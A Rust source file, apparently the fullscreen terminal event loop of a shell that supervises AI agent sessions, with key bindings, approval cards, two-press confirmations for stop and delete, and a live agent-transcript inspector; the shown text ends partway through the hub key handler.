//! The fullscreen event loop: keys in, frames out.
//!
//! One state machine (`state::Panel`), one grid, one timing source. The loop
//! sleeps in `event::poll`; the motion layer decides how long it may sleep
//! (`motion::Motion::next_frame`) and the 500 ms slow tick refreshes the
//! snapshot. When nothing moves and nobody types, the panel costs no CPU.
//!
//! The shell reaches in through [`AppHooks`]: `snapshot()` replaces the console
//! data wholesale, `poll_events()` folds cheap deltas in between snapshots, and
//! the action hooks fire once per key.

use std::io::{self, Write};
use std::time::{Duration, Instant};

use crossterm::event::{self, Event, KeyCode, KeyEvent, KeyModifiers};
use crossterm::terminal;

use crate::motion::{self, Motion};
use crate::quiet::{Quiet, RawWriter};
use crate::render::Palette;
use crate::screen::{Diff, Screen};
use crate::state::{AutoRow, Detail, Focus, Panel, Section, SessionState, Snapshot};

/// The slow tick: snapshot refresh and the shell's own supervisor pass.
const SLOW_TICK: Duration = Duration::from_millis(500);
/// The fast tick: re-read the open agent's live transcript.
///
/// The snapshot is a projection and changes on the scale of a supervisor pass;
/// a worker's thinking and tool output change on the scale of a token. Pulling
/// the block ring this often is a local mutex + copy (the daemon fills it from
/// the same 400 ms wire the snapshot uses), so this costs no round trip and no
/// fan-out — it only decides how soon a new block reaches the screen.
const OUTPUT_TICK: Duration = Duration::from_millis(100);
/// With the help or detail overlay open nothing types, so the loop may sleep
/// longer than a keystroke would like.
const OVERLAY_POLL: Duration = Duration::from_millis(100);

const ENTER_ALT: &str = "\x1b[?1049h";
const LEAVE_ALT: &str = "\x1b[?1049l";
const HIDE_CURSOR: &str = "\x1b[?25l";
const SHOW_CURSOR: &str = "\x1b[?25h";
/// Synchronized output (DEC 2026): a frame lands as one paint, not a flicker.
const SYNC_BEGIN: &str = "\x1b[?2026h";
const SYNC_END: &str = "\x1b[?2026l";

/// How long a second-press confirmation stays armed.
///
/// Stop, unschedule and delete all ask the same "did you mean that?" question,
/// so they share one window: a confirmation that outlives it turns a stray
/// second press minutes later into a delete or an unschedule.
const CONFIRM_TTL: Duration = Duration::from_secs(3);

/// How long a panel hint stays on screen.
///
/// The board contract (F7.9) is "about four seconds, then gone": long enough
/// to read a short sentence, short enough that it never reads as part of the
/// conversation. The next key supersedes it either way.
const HINT_TTL: Duration = Duration::from_secs(4);

/// A key the loop acts on, translated from crossterm.
///
/// One variant per *meaning*, not per keystroke: `j` and `↓` are both [`Key::Down`],
/// so the dispatcher below can never grow a second copy of the movement rules.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Key {
    /// Ctrl+C: leave the panel.
    Close,
    /// Esc: back to INPUT, or close an overlay.
    Cancel,
    /// Enter.
    Submit,
    /// Tab.
    Next,
    /// Shift+Tab.
    Previous,
    /// Text an action key does not claim.
    Char(char),
    Up,
    Down,
    Left,
    Right,
    PageUp,
    PageDown,
    Home,
    End,
    /// `[`: previous pending card.
    PrevCard,
    /// `]`: next pending card.
    NextCard,
    /// `y`: approve the selected card.
    Approve,
    /// `n`: deny the selected card.
    Deny,
    /// `u`: undo an automatic decision.
    Undo,
    /// `x`: stop a session (press twice).
    Stop,
    /// `a`: answer a question or accept finished work, depending on the row.
    Answer,
    /// `d`: delete a session for good (press twice).
    ///
    /// A meaning of its own rather than a stronger [`Key::Stop`]: `x` leaves a
    /// session resumable, `d` does not, so the handlers have to be able to tell
    /// them apart to ask the right question and to refuse the wrong row.
    Remove,
    /// `?`: help.
    Help,
    /// `Ctrl+U`: kill to the start of the draft.
    KillToStart,
    /// `Ctrl+W`: kill the word before the cursor.
    KillWord,
    /// Backspace.
    Backspace,
    /// Delete.
    Delete,
    /// `Alt+A` / `Ctrl+S`: open the Agent Hub.
    OpenHub,
    /// A key with no meaning here.
    Ignore,
}

impl Key {
    /// Translate a key event.
    pub fn from_key_event(key: KeyEvent) -> Self {
        // Ctrl+C always means "get me out", even mid-sentence.
        if key.modifiers.contains(KeyModifiers::CONTROL) && key.code == KeyCode::Char('c') {
            return Key::Close;
        }
        if key.modifiers.contains(KeyModifiers::CONTROL) {
            return match key.code {
                KeyCode::Char('u') => Key::KillToStart,
                KeyCode::Char('w') => Key::KillWord,
                // The reference's legacy binding: the hub is the one screen
                // that shows every agent, so it gets a chord that cannot be
                // typed by accident.
                KeyCode::Char('s') => Key::OpenHub,
                _ => Key::Ignore,
            };
        }
        if key.modifiers.contains(KeyModifiers::ALT) {
            return match key.code {
                KeyCode::Char('a') => Key::OpenHub,
                _ => Key::Ignore,
            };
        }
        match key.code {
            KeyCode::Esc => Key::Cancel,
            KeyCode::Enter => Key::Submit,
            KeyCode::Tab => {
                if key.modifiers.contains(KeyModifiers::SHIFT) {
                    Key::Previous
                } else {
                    Key::Next
                }
            }
            KeyCode::BackTab => Key::Previous,
            KeyCode::Up => Key::Up,
            KeyCode::Down => Key::Down,
            KeyCode::Left => Key::Left,
            KeyCode::Right => Key::Right,
            KeyCode::PageUp => Key::PageUp,
            KeyCode::PageDown => Key::PageDown,
            KeyCode::Home => Key::Home,
            KeyCode::End => Key::End,
            KeyCode::Backspace => Key::Backspace,
            KeyCode::Delete => Key::Delete,
            KeyCode::Char('j') => Key::Char('j'),
            KeyCode::Char('k') => Key::Char('k'),
            KeyCode::Char('[') => Key::PrevCard,
            KeyCode::Char(']') => Key::NextCard,
            KeyCode::Char('y') => Key::Approve,
            KeyCode::Char('n') => Key::Deny,
            KeyCode::Char('u') => Key::Undo,
            KeyCode::Char('x') => Key::Stop,
            KeyCode::Char('a') => Key::Answer,
            KeyCode::Char('d') => Key::Remove,
            KeyCode::Char('?') => Key::Help,
            KeyCode::Char(ch) => Key::Char(ch),
            _ => Key::Ignore,
        }
    }

    /// The character this key types, if any. Only plain characters count: a
    /// modified key is a command, not text.
    pub fn typed_char(event: &Event) -> Option<char> {
        let Event::Key(key) = event else {
            return None;
        };
        if key
            .modifiers
            .intersects(KeyModifiers::CONTROL | KeyModifiers::ALT)
        {
            return None;
        }
        match key.code {
            KeyCode::Char(ch) => Some(ch),
            _ => None,
        }
    }
}

/// What became of a submitted draft.
///
/// The panel clears the composer *after* the shell answers, not before, so the
/// difference between "taken" and "refused" has to travel back with the reply.
/// A refused line that consumed the draft was a message the person watched
/// vanish, and a refusal painted in the success style was worse still: the
/// snapshot then had no such message, so the screen claimed a send that never
/// happened.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Submission {
    /// The supervisor took the line. The composer is consumed, and `reply`
    /// (empty = nothing to add) is written into CHAT.
    Accepted(String),
    /// The line was not sent. The composer keeps the draft and its cursor
    /// exactly as typed, and `notice` (empty = the shell already said it
    /// durably) is the immediate explanation shown under the timeline.
    Rejected(String),
}

/// What the app needs from the shell.
///
/// Every method is an *action*: it is called once per key that names it, and
/// its return value is written back into CHAT as a supervisor line, so feedback
/// always lands where the conversation is instead of in a toast. The two
/// submission methods answer with a [`Submission`] instead, because the panel
/// has to know whether the line was taken before it clears the composer.
pub trait AppHooks {
    /// The current view of the supervisor, pulled on the slow tick and after
    /// every action. Replaces the console data wholesale; UI-owned state
    /// (focus, selection, draft, scroll) survives.
    fn snapshot(&self) -> Snapshot;

    /// Cheap incremental data between snapshots. Pulled once per loop
    /// iteration; the default is "none".
    fn poll_events(&self) -> Vec<PanelEvent> {
        Vec::new()
    }

    /// Advance the shell's own work (a supervisor pass). Called on the slow
    /// tick. Returning `true` means something changed and the frame must be
    /// repainted.
    fn on_idle(&mut self) -> bool {
        false
    }

    /// Send `text` to the supervisor as conversation.
    ///
    /// The shell answers with [`Submission::Accepted`] (the draft is consumed
    /// and the reply line, if any, lands in CHAT) or [`Submission::Rejected`]
    /// (the draft stays in the composer and the notice explains why). A
    /// `String` reply could not tell the two apart, which is how a refused
    /// line was cleared from the composer and reported as sent.
    fn submit(&mut self, text: &str) -> Submission;

    /// Start work from `text` without a supervisor turn in between.
    ///
    /// The panel uses this for the very first thing the person says: with an
    /// empty timeline there is no conversation to continue, so the draft is a
    /// task and not a reply. Every later submission goes to
    /// [`AppHooks::submit`], because from then on the supervisor is the one
    /// deciding what to dispatch. Same acceptance contract as `submit`.
    fn new_task(&mut self, text: &str) -> Submission;

    /// Answer a card: approve it, or deny it.
    fn decide(&mut self, card: &str, approve: bool) -> String;

    /// Take back an automatic decision while its undo window is open.
    fn undo_auto(&mut self, id: &str) -> String;

    /// Remove a scheduled task. Returns the supervisor's reply line.
    ///
    /// A timer fires on its own, so removing one is the only way to stop it:
    /// the panel asks for confirmation first, and this reaches the same
    /// `unschedule` the `/schedule` command uses.
    fn unschedule(&mut self, id: &str) -> String;

    /// Stop a session.
    fn stop_session(&mut self, id: &str) -> String;

    /// Delete a session for good, agent instance and all.
    ///
    /// The panel asks twice and says it cannot be undone, because that is what
    /// this is: the ticket, its durable row and its whole history go, with no
    /// tombstone left behind, so there is no resume to fall back on. A stop
    /// ([`AppHooks::stop_session`]) is the reversible way to make a session
    /// stop working, and the default here says so rather than silently doing
    /// nothing.
    fn delete_session(&mut self, id: &str) -> String {
        format!("▲ {id} {}", aish_i18n::t("shell.board.cannot_delete"))
    }

    /// Revive a settled session from its result card (the hub's `r`).
    ///
    /// A revive is a new generation of the same session: the card is the only
    /// context it starts from, which is why the hub can offer it for `idle`,
    /// `done` and `failed` rows and never for a running one.
    fn revive_session(&mut self, id: &str) -> String {
        format!("▲ {id} {}", aish_i18n::t("shell.board.cannot_revive"))
    }

    /// Answer the question a `◆ 等回答` session is parked on (`a` in SIDE).
    ///
    /// `text` is what the person typed into the answer composer. The default
    /// says the row cannot be answered, which is the honest fallback for a
    /// host that has no supervisor client.
    fn answer_session(&mut self, id: &str, text: &str) -> String {
        let _ = text;
        format!("▲ {id} {}", aish_i18n::t("shell.board.cannot_answer"))
    }

    /// Accept a `◆ 待验收` session's finished work (`a` in SIDE).
    ///
    /// Accepting ends the ticket and releases its dependents; the default
    /// explains itself instead of doing nothing.
    fn accept_session(&mut self, id: &str) -> String {
        format!("▲ {id} {}", aish_i18n::t("shell.board.cannot_accept"))
    }

    /// How many acceptance criteria the work behind `id` was judged against.
    ///
    /// The number is the ticket's contract, not a count the panel can derive:
    /// `a` accepts finished work, and the person agreeing to it should see how
    /// many things were promised. `None` when the host cannot say — the panel
    /// then says the count was not reported rather than inventing one.
    fn review_criteria(&self, id: &str) -> Option<usize> {
        let _ = id;
        None
    }

    /// Forget one old AUTO verdict row (`r` in SIDE).
    ///
    /// Not the 60 s `u` undo: that takes a decision back, this only clears a
    /// row that already happened and is no longer reversible. The supervisor
    /// has no request that forgets a decision, so the default names the
    /// missing capability instead of pretending the row went away.
    fn clear_verdict(&mut self, id: &str) -> String {
        crate::text::cannot_clear_verdict(id)
    }

    /// Recent worker output for `id`, newest last. The hub's inspector shows
    /// it under `Output`; an empty vector means nothing has been written yet.
    fn output_tail(&self, id: &str) -> Vec<String> {
        let _ = id;
        Vec::new()
    }

    /// The structured transcript for `id`, newest last.
    ///
    /// The same information as [`Self::output_tail`] but shaped: a tool call is
    /// a block with its argument summary, a result carries `ok`, and prose can
    /// be rendered as markdown. A host without a block ring returns an empty
    /// vector and the hub falls back to the plain tail.
    fn output_blocks(&self, id: &str) -> Vec<aish_core::OutputBlock> {
        let _ = id;
        Vec::new()
    }

    /// The detail overlay for one row id (a card, an auto entry, an agenda
    /// item, a session or a watch item). `None` when the shell has nothing more
    /// to say.
    fn open_detail(&self, id: &str) -> Option<Detail>;
}

/// One incremental change between snapshots.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PanelEvent {
    /// A new line in CHAT, already worded.
    Message {
        /// True for the supervisor, false for the person.
        sup: bool,
        /// The words.
        text: String,
    },
    /// Something the shell changed that the next `snapshot()` carries; the
    /// panel just repaints.
    Changed,
}

/// Whether any second-press confirmation is armed.
fn confirm_armed(panel: &Panel) -> bool {
    panel.confirm_stop.is_some()
        || panel.confirm_unschedule.is_some()
        || panel.confirm_delete.is_some()
}

/// The shared clock behind every second-press confirmation.
///
/// It opens when the first of them arms and never extends itself: a second
/// destructive key while one is armed either confirms it or disarms it, and
/// neither event buys the next one a fresh window.
#[derive(Default)]
struct ConfirmWindow {
    armed_at: Option<Instant>,
}

impl ConfirmWindow {
    /// Track the confirmations after one key press.
    fn observe(&mut self, panel: &Panel, now: Instant) {
        if !confirm_armed(panel) {
            self.armed_at = None;
        } else if self.armed_at.is_none() {
            self.armed_at = Some(now);
        }
    }

    /// Disarm every confirmation that outlived [`CONFIRM_TTL`].
    ///
    /// Returns whether anything changed, so the loop only repaints when a
    /// confirmation actually expired.
    fn expire(&mut self, panel: &mut Panel, now: Instant) -> bool {
        if self
            .armed_at
            .is_none_or(|at| now.saturating_duration_since(at) <= CONFIRM_TTL)
        {
            return false;
        }
        self.armed_at = None;
        panel.confirm_stop = None;
        panel.confirm_unschedule = None;
        panel.confirm_delete = None;
        true
    }
}

/// Run the fullscreen mode on the real terminal until the user leaves.
pub fn run<H: AppHooks>(mut hooks: H) -> io::Result<()> {
    let palette = Palette::default();

    // Raw mode is what makes a key press reach the loop at all: cooked mode
    // buffers a whole line, so every key would wait for Enter.
    terminal::enable_raw_mode()?;
    let result = (|| -> io::Result<()> {
        // Take fd 1 away from everyone else before anything is painted: while
        // the panel owns the screen, worker output and tracing lines would
        // otherwise land in the frame. The duplicate kept here is what the
        // panel paints through.
        let quiet = match Quiet::enter() {
            Ok((quiet, terminal)) => Some((quiet, terminal)),
            Err(err) => {
                tracing::warn!(%err, "fullscreen: could not divert stdout");
                None
            }
        };
        let mut stdout: Box<dyn Write> = match &quiet {
            Some((_, terminal)) => Box::new(RawWriter::new(terminal.try_clone()?)),
            None => Box::new(io::stdout()),
        };

        stdout.write_all(ENTER_ALT.as_bytes())?;
        stdout.write_all(HIDE_CURSOR.as_bytes())?;
        stdout.flush()?;

        let started = Instant::now();
        let mut motion = Motion::new();
        let (mut width, mut height) = terminal::size()?;
        let mut panel = Panel::default();
        panel.apply_snapshot(hooks.snapshot());
        refresh(&mut panel, width, height);
        let mut screen = Screen::new(width, height);
        let mut shown = Screen::new(1, 1);
        repaint(
            &panel,
            &palette,
            &mut screen,
            &mut shown,
            &mut stdout,
            &mut motion,
            started,
        )?;

        let mut last_tick = Instant::now();
        let mut last_output_tick = Instant::now();
        let mut confirms = ConfirmWindow::default();

        'panel: loop {
            let now = started.elapsed();
            let live = hub_live(&panel);
            let timeout = motion.next_frame(now).unwrap_or_else(|| {
                let base = if panel.overlay_open() {
                    OVERLAY_POLL
                } else {
                    motion::IDLE_POLL
                };
                // An open transcript is the one thing on screen that changes
                // between snapshots; the loop has to wake often enough to show
                // it without a key press.
                if live {
                    base.min(OUTPUT_TICK)
                } else {
                    base
                }
            });
            let mut dirty = false;
            if event::poll(timeout)? {
                // Drain the whole burst: a paste or a held key is one frame,
                // not one frame per key.
                loop {
                    let evt = event::read()?;
                    match evt {
                        Event::Key(key_event) => {
                            if !matches!(
                                key_event.kind,
                                crossterm::event::KeyEventKind::Press
                                    | crossterm::event::KeyEventKind::Repeat
                            ) {
                                continue;
                            }
                            let key = Key::from_key_event(key_event);
                            match apply_key(key, &mut panel, &mut hooks, width, height) {
                                Outcome::Continue => {
                                    // One clock serves every confirmation, and
                                    // it never extends itself.
                                    confirms.observe(&panel, Instant::now());
                                    dirty = true;
                                }
                                Outcome::Close => break 'panel,
                            }
                        }
                        Event::Paste(text) if !panel.overlay_open() => {
                            // A paste is text: it goes to the draft, and pulls
                            // the keyboard to INPUT to show where it landed.
                            panel.focus = Focus::Input;
                            for ch in text.chars() {
                                panel.insert_char(ch);
                            }
                            dirty = true;
                        }
                        Event::Resize(w, h) => {
                            // The grid, the side list and the key handlers all
                            // read the geometry, so a resize re-derives them.
                            width = w;
                            height = h;
                            screen = Screen::new(w, h);
                            shown = Screen::new(1, 1);
                            refresh(&mut panel, w, h);
                            dirty = true;
                        }
                        _ => {}
                    }
                    if !event::poll(Duration::ZERO)? {
                        break;
                    }
                }
            }

            // An armed confirmation expires on its own, whichever it is.
            if confirms.expire(&mut panel, Instant::now()) {
                dirty = true;
            }

            // So does a panel hint: it answers one key press, and a line that
            // outlives it crowds the timeline it sits under.
            if panel.expire_hint(HINT_TTL) {
                dirty = true;
            }

            // Incremental events: folded in without a rebuild.
            let mut appended = false;
            for event in hooks.poll_events() {
                match event {
                    PanelEvent::Message { sup, text } => {
                        // An incremental line is the shell's own, so it belongs
                        // in the timeline the next snapshot rebuilds; the panel
                        // only has to paint it until then.
                        let line = crate::state::TimelineItem::Message {
                            who: if sup {
                                crate::state::Who::Sup
                            } else {
                                crate::state::Who::You
                            },
                            text,
                            at: clock(),
                        };
                        panel.snapshot.timeline.push(line);
                        panel.reanchor();
                        appended = true;
                        dirty = true;
                    }
                    PanelEvent::Changed => dirty = true,
                }
            }
            // A line appended here grows the timeline exactly like one that
            // arrived in a snapshot, so the browsing window must be re-anchored
            // the same way — otherwise the line being read drifts under the
            // cursor until the next slow tick catches up.
            if appended {
                refresh(&mut panel, width, height);
            }

            // The slow tick: the shell's own pass and a fresh snapshot.
            if last_tick.elapsed() >= SLOW_TICK {
                last_tick = Instant::now();
                if hooks.on_idle() {
                    dirty = true;
                }
                let fresh = hooks.snapshot();
                let changed = fresh != panel.base;
                if changed {
                    panel.apply_snapshot(fresh);
                    refresh(&mut panel, width, height);
                    dirty = true;
                }
                // The transcript is normally pulled by the fast tick below;
                // one more read here keeps it in step with a snapshot that
                // just changed the roster underneath it.
                if refresh_hub_output(&mut panel, &hooks) {
                    dirty = true;
                }
            }

            // The fast tick: the selected agent's live transcript. Only an
            // open inspector on a running agent is worth a repaint between
            // snapshots; anything else waits for the slow tick.
            if last_output_tick.elapsed() >= OUTPUT_TICK {
                last_output_tick = Instant::now();
                if hub_live(&panel) && refresh_hub_output(&mut panel, &hooks) {
                    dirty = true;
                }
            }

            let animated = motion.next_frame(started.elapsed()).is_some();
            if dirty || animated {
                repaint(
                    &panel,
                    &palette,
                    &mut screen,
                    &mut shown,
                    &mut stdout,
                    &mut motion,
                    started,
                )?;
            }
        }

        // Leaving the alternate screen happens here, while the panel still
        // owns the terminal handle.
        let _ = stdout.write_all(LEAVE_ALT.as_bytes());
        let _ = stdout.write_all(SHOW_CURSOR.as_bytes());
        let _ = stdout.flush();
        drop(stdout);
        drop(quiet);
        Ok(())
    })();

    // Raw mode is the terminal's, not fd 1's, so it is restored outside.
    let _ = terminal::disable_raw_mode();
    result
}

/// Paint the frame and write its diff, then apply the motion layer.
fn repaint(
    panel: &Panel,
    palette: &Palette,
    screen: &mut Screen,
    shown: &mut Screen,
    out: &mut dyn Write,
    motion: &mut Motion,
    started: Instant,
) -> io::Result<()> {
    crate::view::draw(panel, palette, screen);
    motion.decorate(screen, panel, started.elapsed());
    let diff = if shown.width() == screen.width() && shown.height() == screen.height() {
        screen.diff(shown)
    } else {
        screen.render_full()
    };
    write_diff(out, &diff)?;
    // The painted grid becomes the baseline; the old baseline is what the next
    // frame clears and overwrites, so neither is allocated again.
    std::mem::swap(screen, shown);
    if (screen.width(), screen.height()) != (shown.width(), shown.height()) {
        *screen = Screen::new(shown.width(), shown.height());
    }
    Ok(())
}

/// Write one diff wrapped in synchronized-output markers.
fn write_diff(out: &mut dyn Write, diff: &Diff) -> io::Result<()> {
    out.write_all(SYNC_BEGIN.as_bytes())?;
    out.write_all(&diff.bytes)?;
    out.write_all(SYNC_END.as_bytes())?;
    out.flush()
}

/// `HH:MM`, for the lines this loop appends itself.
///
/// The shell's own `clock_at` formats in the local timezone; a loop-local
/// UTC conversion made every incrementally appended line disagree with the
/// snapshot's timestamps by the UTC offset, so both read the same clock.
fn clock() -> String {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs();
    crate::view::clock_at_secs(now)
}

/// Re-derive everything the layout owns that keys read: the SIDE row list and
/// the CHAT window. Both are geometry, so they are refreshed on every resize,
/// snapshot and focus change instead of being recomputed per key.
///
/// The CHAT window is written back from the frame that was painted, not from
/// the anchor the last key wrote: a pinned card offsets it, and a browsing
/// window moves with the timeline's growth. Keys that act on the view — `↑`
/// starting from the visible row, `y`/`n` refusing a card that is off screen —
/// therefore describe what the person is actually looking at.
fn refresh(panel: &mut Panel, width: u16, height: u16) {
    panel.set_side_items(crate::view::side_items(panel, width, height));
    let geom = crate::view::layout(panel, width, height);
    panel.sync_chat(&geom.chat.window());
}

/// Show one line of panel feedback in CHAT's title tail.
///
/// The line is *not* pushed into the timeline: a snapshot rebuilds the timeline
/// from the shell's own history every 500 ms, so a panel-owned entry would have
/// to be re-appended on every frame — and re-appending is what put an old hint
/// below newer lines and let the same hint appear twice. [`Panel::say`] keeps a
/// single transient string instead, which the layout paints in CHAT's title tail
/// and the loop expires on its own.
fn say(panel: &mut Panel, text: &str) {
    panel.say(text);
}

/// Apply one key. Returns the outcome the loop acts on.
fn apply_key<H: AppHooks>(
    key: Key,
    panel: &mut Panel,
    hooks: &mut H,
    width: u16,
    height: u16,
) -> Outcome {
    if key == Key::Close {
        return Outcome::Close;
    }

    // The hub owns the whole keyboard while it is open: it is a screen, not a
    // pane, so nothing behind it may act on a key.
    if panel.hub.is_some() {
        hub_key(key, panel, hooks, width, height);
        return Outcome::Continue;
    }

    // The hub's open key works from any pane: it is a screen over the console,
    // not a fourth focus, so a person never has to walk to a particular pane
    // first.
    if key == Key::OpenHub {
        panel.hub = Some(crate::hub::Hub::open(
            &panel.snapshot,
            panel.side_sel.as_deref(),
        ));
        return Outcome::Continue;
    }

    // An overlay owns the keyboard until it closes (§3): every other key is
    // swallowed, so a stray `y` can never decide a card behind it.
    if panel.overlay_open() {
        match key {
            Key::Cancel | Key::Submit | Key::Help | Key::Char('q') => panel.close_overlays(),
            // Long content scrolls: a full command with its rationale does not
            // fit 60% of any screen, and a detail that cannot be read to the end
            // is a detail that hides the thing the user pressed Enter for.
            Key::Up | Key::Char('k') => {
                panel.detail_scroll = panel.detail_scroll.saturating_sub(1);
            }
            Key::Down | Key::Char('j') => {
                panel.detail_scroll = panel.detail_scroll.saturating_add(1);
            }
            Key::PageUp => {
                panel.detail_scroll = panel.detail_scroll.saturating_sub(10);
            }
            Key::PageDown => {
                panel.detail_scroll = panel.detail_scroll.saturating_add(10);
            }
            _ => {}
        }
        return Outcome::Continue;
    }

    match key {
        Key::Next => {
            let focus = panel.focus.next();
            enter_focus(panel, focus, width, height);
            return Outcome::Continue;
        }
        Key::Previous => {
            let focus = panel.focus.previous();
            enter_focus(panel, focus, width, height);
            return Outcome::Continue;
        }
        Key::Cancel => {
            if panel.confirm_stop.take().is_some() {
                return Outcome::Continue;
            }
            if panel.confirm_unschedule.take().is_some() {
                return Outcome::Continue;
            }
            if panel.confirm_delete.take().is_some() {
                return Outcome::Continue;
            }
            // An open answer composer is dismissed by Esc before the focus
            // rule runs: Esc must mean "abandon this answer", never "move the
            // keyboard" while a question's reply is half-typed — and the
            // abandoned words are dropped, so a stray answer cannot land in
            // the ordinary composer later.
            if panel.answering.take().is_some() {
                panel.draft.clear();
                panel.cursor = 0;
                return Outcome::Continue;
            }
            panel.focus = Focus::Input;
            return Outcome::Continue;
        }
        _ => {}
    }

    match panel.focus {
        Focus::Input => input_key(key, panel, hooks),
        Focus::Chat => chat_key(key, panel, hooks),
        Focus::Side => side_key(key, panel, hooks),
    }
    // One refresh for every key: a key can move the selection, append a line or
    // change what the hook returned, and the geometry keys read (SIDE rows, the
    // CHAT scroll bound) must describe the frame the *next* key acts on.
    refresh(panel, width, height);
    Outcome::Continue
}

/// Move focus, applying the per-pane entry rules (§3): CHAT lands on the oldest
/// pending card, and any focus change disarms a pending stop.
fn enter_focus(panel: &mut Panel, focus: Focus, width: u16, height: u16) {
    panel.confirm_stop = None;
    panel.confirm_unschedule = None;
    panel.confirm_delete = None;
    match focus {
        Focus::Chat => {
            panel.focus_chat();
            // The selection may have moved to a card above the fold; refresh so
            // the scroll bound matches the frame the next key will act on.
            refresh(panel, width, height);
        }
        other => {
            panel.focus = other;
            refresh(panel, width, height);
        }
    }
}

/// The largest meaningful inspector scroll for the selected agent.
///
/// A free function rather than a closure: the key handler mutates the hub's
/// scroll in the same arm that reads this bound, and a closure would hold the
/// hub borrowed across the write.
fn hub_scroll_max(
    hub: &crate::hub::Hub,
    snapshot: &Snapshot,
    text_width: u16,
    body_rows: u16,
) -> u16 {
    let showing_selected = hub.output_id.as_deref() == hub.selected.as_deref();
    let output: &[String] = if showing_selected { &hub.output } else { &[] };
    let blocks: &[aish_core::OutputBlock] = if showing_selected { &hub.blocks } else { &[] };
    let rows = crate::hub::inspector(hub.selected(snapshot), blocks, output, text_width);
    crate::hub::max_scroll(&rows, text_width, body_rows)
}

/// Whether the open inspector is watching an agent that is running right now.
///
/// Only a running agent produces new transcript, and only an open inspector
/// with a resolved id reads one; every other frame can wait for the slow tick.
fn hub_live(panel: &Panel) -> bool {
    let Some(hub) = panel.hub.as_ref() else {
        return false;
    };
    if hub.output_id.is_none() {
        return false;
    }
    hub.selected(&panel.snapshot)
        .is_some_and(|row| row.state == SessionState::Running)
}

/// Re-read the selected agent's live transcript on the fast tick.
///
/// The inspector shows a worker's output, which is not part of the snapshot: it
/// is a pair of rings the shell keeps appending to (structured blocks when the
/// worker has them, plain lines otherwise). The read is a mutex + slice copy,
/// so it cannot stall the frame loop. Returns whether anything changed.
fn refresh_hub_output<H: AppHooks>(panel: &mut Panel, hooks: &H) -> bool {
    let Some(hub) = panel.hub.as_mut() else {
        return false;
    };
    let Some(id) = hub.output_id.clone() else {
        return false;
    };
    let blocks = hooks.output_blocks(&id);
    let tail = hooks.output_tail(&id);
    let changed = blocks != hub.blocks || tail != hub.output;
    if changed {
        hub.blocks = blocks;
        hub.output = tail;
    }
    changed
}

/// The hub's keys. Every key the hub does not name is swallowed: the screen
/// behind it must never act on a keystroke meant for the roster.
///
/// `Esc` walks back one screen at a time — filter, then detail, then the
/// console — so the selection (the hub's id anchor) survives every step.
fn hub_key<H: AppHooks>(key: Key, panel: &mut Panel, hooks: &mut H, width: u16, height: u16) {
    let Some(mut hub) = panel.hub.take() else {
        return;
    };
    let snapshot = panel.snapshot.clone();
    let split = crate::hub::split(width);
    let text_width = crate::hub::inspector_text_width(width);
    let body_rows = height.saturating_sub(3);
    // Feedback the hub writes back to CHAT, applied after the hub is restored
    // (the panel owns the hint row, the hub owns the screen).
    let mut note: Option<String> = None;
    let mut close = false;

    // A filter being typed owns printable keys: `/` is what starts it, and
    // every other key would otherwise be a command the person cannot see.
    if hub.filtering {
        match key {
            Key::Char(ch) => hub.filter_push(ch, &snapshot),
            Key::Backspace => hub.filter_backspace(&snapshot),
            Key::Submit => hub.filtering = false,
            Key::Cancel => hub.filter_clear(&snapshot),
            _ => {}
        }
        panel.hub = Some(hub);
        return;
    }

    // An armed `x` is answered first: the same key confirms, anything else
    // disarms and falls through to the normal handler.
    if let Some(armed) = hub.confirm_stop.take() {
        if key == Key::Stop {
            note = Some(hooks.stop_session(&armed));
            panel.hub = Some(hub);
            say(panel, &note.unwrap_or_default());
            return;
        }
        if key == Key::Cancel {
            panel.hub = Some(hub);
            return;
        }
    }
    // An armed `d` follows the same rule and is checked on its own: the two
    // ask for different things, so only `d` may confirm a delete and only `x`
    // a stop.
    if let Some(armed) = hub.confirm_delete.take() {
        if key == Key::Remove {
            note = Some(hooks.delete_session(&armed));
            panel.hub = Some(hub);
            say(panel, &note.unwrap_or_default());
            return;
        }
        if key == Key::Cancel {
            panel.hub = Some(hub);
            return;
        }
    }

    // The inspector scrolls; the roster moves the cursor. A narrow screen in
    // inspector mode scrolls, because the roster is not on screen.
    let scrolling = hub.screen == crate::hub::HubScreen::Detail || (!split && hub.narrow_detail);

    match key {
        Key::Cancel => match hub.screen {
            crate::hub::HubScreen::Detail => {
                // Back to the roster, cursor intact.
                hub.screen = crate::hub::HubScreen::Roster;
                hub.scroll = 0;
            }
            crate::hub::HubScreen::Roster if !split && hub.narrow_detail => {
                hub.narrow_detail = false;
            }
            crate::hub::HubScreen::Roster if !hub.filter.is_empty() => {
                hub.filter_clear(&snapshot);
            }
            crate::hub::HubScreen::Roster => close = true,
        },
        // `Tab` is the narrow-screen swap; on a wide screen both columns are
        // already up, so it has nothing to do.
        Key::Next | Key::Previous if !split && hub.screen == crate::hub::HubScreen::Roster => {
            hub.narrow_detail = !hub.narrow_detail;
        }
        Key::Next | Key::Previous => {}
        Key::Up | Key::Char('k') => {
            if scrolling {
                hub.scroll = hub.scroll.saturating_sub(1);
            } else {
                hub.step(&snapshot, -1);
            }
        }
        Key::Down | Key::Char('j') => {
            if scrolling {
                let max = hub_scroll_max(&hub, &snapshot, text_width, body_rows);
                hub.scroll = hub.scroll.saturating_add(1).min(max);
            } else {
                hub.step(&snapshot, 1);
            }
        }
        Key::PageUp => {
            if scrolling {
                hub.scroll = hub.scroll.saturating_sub(10);
            } else {
                hub.step(&snapshot, -crate::hub::page_step());
            }
        }
        Key::PageDown => {
            if scrolling {
                let max = hub_scroll_max(&hub, &snapshot, text_width, body_rows);
                hub.scroll = hub.scroll.saturating_add(10).min(max);
            } else {
                hub.step(&snapshot, crate::hub::page_step());
            }
        }
        Key::Home => {
            if scrolling {
                hub.scroll = 0;
            } else {
                hub.jump(&snapshot, false);
            }
        }
        Key::End => {
            if scrolling {
                hub.scroll = hub_scroll_max(&hub, &snapshot, text_width, body_rows);
            } else {
                hub.jump(&snapshot, true);
            }
        }
        Key::Submit => {
            match hub.selected(&snapshot) {
                Some(row) => {
                    // Opening the detail is the hub's own screen change; the
                    // output tail is fetched once, so the inspector shows what
                    // the worker actually wrote instead of an empty `Output`.
                    let id = row.id.clone();
                    hub.screen = crate::hub::HubScreen::Detail;
                    hub.scroll = 0;
                    hub.output = hooks.output_tail(&id);
